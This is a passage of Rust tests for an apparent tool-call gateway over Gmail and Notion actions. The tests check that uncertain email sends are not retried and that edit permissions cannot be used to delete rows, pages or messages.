    office.fake("/composio/tools/execute/GMAIL_SEND_EMAIL", ResponseTemplate::new(504)).await;
    let body = office.body("gmail_send", json!({ "recipient_email": "a@b.c" }));
    assert_eq!(post(office.url.clone(), body.clone()).await.0, 502);
    let (status, again) = post(office.url.clone(), body).await;
    assert_eq!(status, 403);
    assert!(again["message"].as_str().unwrap().contains("may have happened"), "{again}");

    // A clear no is different: the same call may be tried again
    let no = ResponseTemplate::new(200).set_body_json(json!({ "successful": true, "data": { "success": false, "error": "no such draft" } }));
    office.fake("/composio/tools/execute/GMAIL_SEND_DRAFT", no).await;
    let body = office.body("gmail_send_draft", json!({ "draft_id": "r1" }));
    for _ in 0..2 {
        assert_eq!(post(office.url.clone(), body.clone()).await.1["error"], "provider_error");
    }
    assert_eq!(office.requests().await, 3);
    assert_eq!(office.see(LEDGER).await, json!([["gmail_send", "unknown", null], ["gmail_send_draft", "failed", null]]));
}

#[tokio::test]
async fn an_edit_can_not_be_used_to_delete() {
    let office = office("Manager").await;
    office.settings(json!({ "edits": "allow" })).await;
    for (tool, args) in [
        ("notion_update_row", json!({ "row_id": "1", "delete_row": true })),
        ("notion_rewrite_page", json!({ "page_id": "1", "new_children": [] })),
        ("gmail_label", json!({ "message_id": "1", "add_label_ids": ["TRASH"] })),
    ] {
        assert_eq!(office.call(tool, args).await.1["error"], "refused", "{tool}");
    }
    assert_eq!(office.requests().await, 0);
}
